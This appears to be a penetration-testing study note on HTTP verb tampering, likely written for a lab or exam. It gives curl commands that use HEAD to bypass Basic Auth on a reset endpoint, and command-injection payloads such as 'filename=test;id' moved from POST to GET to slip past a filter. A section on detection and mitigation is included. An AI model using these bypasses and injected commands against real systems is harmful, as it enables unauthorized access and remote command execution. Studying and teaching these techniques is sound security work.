# 17 — HTTP Verb Tampering
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!TLDR]
> **WHEN:** An endpoint returns `401 Unauthorized` (Basic Auth) OR a security filter/WAF blocks your injection payload on a specific HTTP method (e.g., `POST`).
>
> **FLOW:** ENUMERATE METHODS → TEST ALTERNATE VERBS (HEAD/PUT) → CONVERT METHOD (POST↔GET) → BYPASS AUTH/FILTER → EXPLOIT
>
> **PRIMARY CHECKS:** `curl -X OPTIONS`, `curl -X HEAD`, Burp Suite "Change Request Method"
>
> **GOAL:** Bypass directory-level authentication or method-specific input validation filters to execute privileged actions or inject malicious payloads.

---

## 🎯 OBJECTIVE

Exploit inconsistent HTTP method handling. Web servers or applications often apply authentication or security filters to specific verbs (like `GET` or `POST`) but forget to restrict others (like `HEAD`, `PUT`, or `DELETE`). By changing the HTTP verb, you can bypass these controls while still triggering the underlying server-side logic.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Fuzz HTTP methods using a custom wordlist or Burp Intruder
for method in GET POST HEAD PUT DELETE PATCH OPTIONS TRACE; do
    echo -n "Testing $method: "
    curl -s -o /dev/null -w "%{http_code}" -X "$method" "http://target.com/admin/"
    echo ""
done
```

## Manual

### Method Enumeration & Auth Checks

```bash
# 1. Check if directory requires authentication
curl -i http://target.com/admin/reset.php
# Look for: HTTP/1.1 401 Unauthorized + WWW-Authenticate header

# 2. Enumerate supported/allowed methods
curl -i -X OPTIONS http://target.com/admin/reset.php
# Look for: Allow: POST, OPTIONS, HEAD, GET
```

### Filter Bypass Identification

```bash
# 1. Trigger security filter with POST
curl -X POST http://target.com/ -d "filename=test;id"
# Look for: "Malicious Request Denied!" or 403 Forbidden

# 2. Test the exact same payload with GET
curl "http://target.com/?filename=test;id"
# Look for: 200 OK (Filter bypassed)
```

> [!CHECK]  
> **Look for:**
> - `401 Unauthorized` on `GET` but `200 OK` on `HEAD` or `OPTIONS`.
> - WAF/Filter blocking `POST` parameters but ignoring `GET` parameters (or vice versa).
> - `Allow` headers revealing unexpected methods like `PUT`, `DELETE`, or `TRACE`.

---

# 🧭 02 — DECISION TREE

```text
                     TARGET ENDPOINT IDENTIFIED
                          │
            ┌─────────────┴─────────────┐
            ▼                           ▼
     Returns 401 Auth?          Payload Blocked by WAF/Filter?
            │                           │
            ▼                           ▼
     Test Alternate Verbs       Convert Request Method
     (HEAD, PUT, DELETE)        (POST → GET, or GET → POST)
            │                           │
            ▼                           ▼
     Returns 200 OK?            Returns 200 OK / No Block?
      │           │              │           │
     YES          NO            YES          NO
      │           │              │           │
      ▼           ▼              ▼           ▼
 Check if action  Move on   Escalate Payload  Try other encodings
 executed (e.g.,          (e.g., Command       or HTTP methods
 files deleted)            Injection, SQLi)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Authentication Bypass via `HEAD`

> [!WHEN]  
> An admin endpoint (e.g., `/admin/reset.php`) is protected by HTTP Basic Auth, but you need to trigger its function.

### CHECK
```bash
curl -i http://target.com/admin/reset.php
# Returns 401 Unauthorized
```

### EXPLOIT
```bash
# Send a HEAD request. 
# The server processes the PHP code (deleting files) but returns only headers.
curl -i -X HEAD http://target.com/admin/reset.php

# Expected: HTTP/1.1 200 OK (Empty body, but action executed)
```

> [!TIP]  
> If `HEAD` is blocked, try `PUT`, `DELETE`, `PATCH`, or `OPTIONS`. Sometimes poorly configured `.htaccess` files only restrict `GET` and `POST`.

### VERIFY
```bash
# Check if the state changed (e.g., files were deleted)
curl -i http://target.com/admin/
```

---

## Attack Vector 2 — Security Filter Bypass (POST to GET)

> [!WHEN]  
> A WAF or application-level filter blocks malicious characters (like `;`, `|`, `'`) in `POST` bodies, but the backend logic accepts `GET` parameters without filtering.

### CHECK
```http
POST / HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

filename=test;id
```
*Response: `Malicious Request Denied!`*

### EXPLOIT (Burp Suite)
1. Intercept the blocked `POST` request in Burp.
2. Right-click the request → **Change Request Method**.
3. Burp automatically moves the body parameters to the URL query string.
4. Forward the new `GET` request.

### EXPLOIT (CLI)
```bash
# URL encode the payload and send as GET
curl "http://target.com/?filename=file1%3B%20cp%20/flag.txt%20./"
```

### VERIFY
```bash
# Check if the command injection worked
curl http://target.com/flag.txt
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# For Auth Bypass: Verify the state changed
curl -s http://target.com/admin/ | grep -c "file" # Should be 0 if reset worked

# For Filter Bypass: Verify payload execution
curl -s http://target.com/flag.txt | grep -q "HTB" && echo "RCE SUCCESS"
```

> [!SUCCESS]  
> The protected action executed without credentials, or the malicious payload bypassed the filter and executed on the server.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Verb tampering often changes application state (e.g., deleting files via a reset function).

### Action
- If you deleted files via an auth bypass, note this in your report as it impacts availability.
- If you created files via command injection, remove them if possible (`rm file1 flag.txt`).

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
HTTP VERB TAMPERING
│
├── Auth Bypass (401 Unauthorized)
│      └── Test HEAD, PUT, DELETE, OPTIONS
│      └── If 200 OK → Check if backend action executed
│
├── Filter/WAF Bypass (Payload Blocked)
│      └── Identify blocked method (usually POST)
│      └── Convert to alternate method (GET)
│      └── Escalate payload (Cmd Injection, SQLi, XSS)
│
└── Tools
       └── curl -X <METHOD>
       └── Burp Suite → "Change Request Method"
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Action |
|---|---|
| Enumerate Methods | `curl -i -X OPTIONS http://target.com/admin/` |
| Test Auth Bypass | `curl -i -X HEAD http://target.com/admin/reset.php` |
| Test PUT/DELETE | `curl -i -X PUT http://target.com/admin/` |
| Filter Bypass (CLI) | Change `curl -X POST -d "param=val"` to `curl "URL?param=val"` |
| Filter Bypass (Burp) | Right-click request → **Change Request Method** |
| Check Allowed Headers | Look for `Allow: GET, POST, HEAD, OPTIONS` in response |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Auth Bypass via HEAD | `200 OK` responses to `HEAD` on protected directories | **Apache:** Use `<LimitExcept GET POST> Require all denied </LimitExcept>` |
| Auth Bypass via PUT/DELETE | Unexpected methods in access logs | **Nginx:** `if ($request_method !~ ^(GET|POST)$ ) { return 405; }` |
| Filter Bypass (POST→GET) | WAF logs showing blocked POST but allowed GET with same payload | **Code:** Apply input validation/sanitization globally, regardless of `$_SERVER['REQUEST_METHOD']` |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **HTTP methods are just suggestions to poorly written code.** A developer might wrap their authentication check in `if ($_SERVER['REQUEST_METHOD'] == 'GET')`, but the actual database query or file deletion happens unconditionally below it. Always test `HEAD` on 401 endpoints, and always flip `POST` to `GET` (and vice versa) when a WAF blocks your payload.

> [!TLDR]  
> **1. 401 Auth? → Try `HEAD`. 2. WAF Block? → Flip `POST` to `GET`. 3. Verify state change or payload execution.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

